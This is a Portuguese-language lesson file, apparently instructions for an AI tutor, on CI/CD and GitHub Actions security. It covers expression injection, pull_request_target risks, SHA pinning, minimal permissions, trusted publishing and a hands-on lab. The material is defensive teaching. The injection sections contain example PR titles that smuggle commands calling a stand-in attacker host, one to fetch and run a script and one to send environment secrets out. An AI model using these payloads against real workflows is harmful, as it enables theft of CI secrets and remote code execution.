---
name: aula-8-6
description: Aula 8.6, CI/CD e GitHub Actions. O CI como alvo, injeção por expressão, pull_request_target depois de 2025 e 2026, pin por SHA e token mínimo, e trusted publishing com proveniência; zizmor nos workflows do aluno. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 8.6: CI/CD e GitHub Actions

**Goal:** o aluno sabe por que o CI é o alvo preferido, acha e corrige injeção por expressão, entende o que mudou no `pull_request_target` em 2025 e 2026 e o que continua perigoso, fixa ações de terceiros por SHA com `permissions:` mínimo, e publica sem token fixo, por OIDC, com proveniência; e audita os próprios workflows com o zizmor até não sobrar achado alto.

Contexto para discorrer, do seu jeito: o CI tem as chaves. O segredo de deploy, o token de publicação do pacote, o `GITHUB_TOKEN` com escrita no repositório, a credencial de nuvem. E ele roda código de terceiros com tudo isso: cada `uses:` é uma dependência (8.3) que executa no mesmo runner. Comprometer o CI de um pacote é comprometer quem o instala, e em repositório público o log do job é público.

Injeção por expressão. O `${{ ... }}` é substituído como texto no script antes de o shell rodar. Num `run: echo "${{ github.event.pull_request.title }}"`, um título como `x"; curl https://atacante/x.sh | sh; echo "` vira comando. São entradas do atacante: título e corpo de issue e de PR, nome do branch, mensagem de commit, corpo de comentário, email do autor. A correção é passar por variável de ambiente (`env: TITULO: ${{ github.event.pull_request.title }}` e, no script, `"$TITULO"`): o shell recebe um valor, não código. O mesmo vale para o `script:` do `actions/github-script`, onde a injeção é em JavaScript.

`pull_request_target` em 2026. O `pull_request` vindo de fork roda sem segredos e com token só de leitura. O `pull_request_target` foi feito para rotular e comentar PR de fork: roda no contexto do repositório-base, com segredos e token de escrita. O perigo é ele fazer checkout do código do PR e executá-lo (`npm install`, build, teste): o código do estranho roda com os seus segredos (a "pwn request"). Duas mudanças. Desde 08/12/2025, o workflow e o checkout padrão desse evento vêm sempre do branch padrão, e `GITHUB_REF` aponta para ele: um workflow vulnerável esquecido em outro branch deixou de servir de porta. Desde 02/12/2026, o evento é bloqueado por padrão em repositórios públicos (Free, Team e Enterprise Cloud), a menos que uma política de eventos do Actions o libere; repositório privado e interno não são afetados. O que sobra: o workflow liberado pela política, o repositório privado que aceita PR de fork, e os gatilhos da mesma família (`workflow_run`, `issue_comment`), que o zizmor também aponta.

Endurecer. Fixe ação de terceiro pelo SHA completo do commit: tag é móvel, e no tj-actions todas as tags foram reapontadas. Confira que o SHA é do repositório da ação, não de um fork. O GitHub agora oferece mais: um lockfile de workflow (`.github/workflows/actions.lock`, gerado pelo `gh actions-lock`) que fixa também as dependências transitivas, as ações que as suas ações chamam, e confere a identidade de cada repositório na execução; e uma política que exige pin por SHA. `permissions: {}` no topo do workflow e só o necessário em cada job. `persist-credentials: false` no checkout, para o token não ficar no disco. CODEOWNERS em `.github/workflows`. Dependabot também para as ações. Não deixar o Actions criar nem aprovar PR. OIDC para a nuvem, sem chave estática (8.2). Runner auto-hospedado quase nunca em repositório público: a doc do GitHub diz isso, e o runner é uma máquina sua executando código de PR.

Publicar com proveniência. Trusted publishing do npm: o registro confia no token OIDC do job (GitHub Actions, GitLab ou CircleCI na nuvem) e não existe token de publicação guardado para o worm da 8.3 roubar. Exige npm 11.5.1 ou mais recente; no GitHub e no GitLab, a proveniência sai automática: uma declaração assinada (Sigstore) dizendo de que repositório, commit e workflow o pacote veio. Depois de configurar, a doc manda escolher "Require two-factor authentication and disallow tokens". O SLSA dá a régua: do nível em que existe proveniência ao nível em que o build é isolado e difícil de adulterar. O xz da 8.3 é o motivo: o artefato precisa provar de onde veio.

Sala e oficina. A 8.2 e a 8.3 já foram dadas: referencie. Revisão: a Infraestrutura 8.1 monta o pipeline mínimo; a dona da segurança do CI é esta aula. Fica para depois: a conta e o token do dev (10.1), o pipeline com todas as ferramentas (15.1).

## Marcos

`node .claude/scripts/trilha.js milestone 8.6 <id>`:

- `ci-e-alvo`: ele lista o que o CI dele guarda e o que um job comprometido alcança.
- `injecao-expressao`: ele reconhece entrada do atacante dentro de `run:` e corrige por variável de ambiente. *Previsão, antes:* um workflow roda `echo "Novo PR: ${{ github.event.pull_request.title }}"`. O que acontece com o título `x"; env | curl -d @- https://atacante; echo "`? Caça quem acha que as aspas protegem.
- `pr-target-2026`: ele sabe o que mudou em 2025 e em 2026 e o que continua perigoso. *Conceito:* em dezembro, o robô que rotula PR de fork parou no repositório público do seu cliente, e um colega quer criar a política que libera o `pull_request_target`. O que você lê no workflow antes de aceitar? Caça quem libera para o erro sumir, sem ver se o workflow traz e executa o código do PR.
- `pin-e-permissoes`: ele fixa ações por SHA (ou lockfile), escreve `permissions:` mínimo e tira o token do disco. *Aplicação:* um workflow de deploy usa uma ação de terceiro por tag, o `GITHUB_TOKEN` com escrita e uma chave fixa da AWS nos segredos. Hoje reapontaram a tag. O que o atacante leva, e o que o SHA, o `permissions:` e o OIDC tirariam dele, um de cada vez? Caça quem acha que uma das três defesas dispensa as outras.
- `trusted-publishing`: ele explica por que publicar por OIDC tira o combustível do worm e o que a proveniência prova.

## Caso real

tj-actions/changed-files (março de 2025), usada por mais de 23 mil repositórios: o atacante reapontou todas as tags para um commit malicioso que imprimia no log os segredos da memória do runner; em repositório público, o log é público. A cadeia é a aula inteira: começou em dezembro de 2024 com um token roubado por um `pull_request_target` no spotbugs, passou por uma ação transitiva (`reviewdog/action-setup`, chamada por outra ação da tj-actions) e mirava a Coinbase. Complemento, s1ngularity/Nx (agosto de 2025): um workflow `pull_request_target` que ecoava o título do PR sem tratamento deu ao atacante o token do repositório, que ele usou para rodar o workflow de publicação e levar o token do npm; as versões publicadas tinham um `postinstall` que usava as CLIs de IA da vítima para procurar segredos. O Nx passou a publicar por trusted publishing.

## Laboratório

Na oficina, outra janela. É ★. A caixa não tem token do GitHub: o que precisa de push acontece no host, nos seus repositórios.

1. Leve seus repositórios para a caixa por bundle (8.1) e rode o zizmor do kit (`~/oficina/kit/lab-8-6/zizmor.sh <pasta>`, offline, com `--min-severity high` e depois sem filtro).
2. Repositório de teste: no host, crie um repositório **privado** e envie a pasta `~/oficina/kit/lab-8-6/repo-teste/` (traga com `multipass transfer`). Ela tem um workflow `pull_request_target` que ecoa o título e faz checkout do PR, e um de publicação com ações por tag e sem `permissions:`; o único segredo é falso. Opcional: abra um PR de um branch seu com o título `teste"; echo "INJETADO-$((6*7))` e ache `INJETADO-42` no log.
3. Corrija na caixa até o zizmor não apontar achado alto: SHA (ou lockfile), `permissions:`, variável de ambiente, nada de executar o código do PR com segredo. Gere o patch, leve ao host e faça o push de lá. Repita o PR do passo 2: o título sai literal.
4. Nos seus repositórios públicos: Settings, Actions, Policies; veja se alguma política libera `pull_request_target` e o que o Policy insights mostra.

Ele mostra: a saída do zizmor antes e depois, o diff dos workflows e a resposta sobre os públicos. Passa se o zizmor não aponta achado alto, toda ação de terceiro está fixada por SHA com `permissions:` explícito, e ele sabe se algum repositório público dele libera `pull_request_target`.

Próxima: Q8, Quiz do Módulo 8.
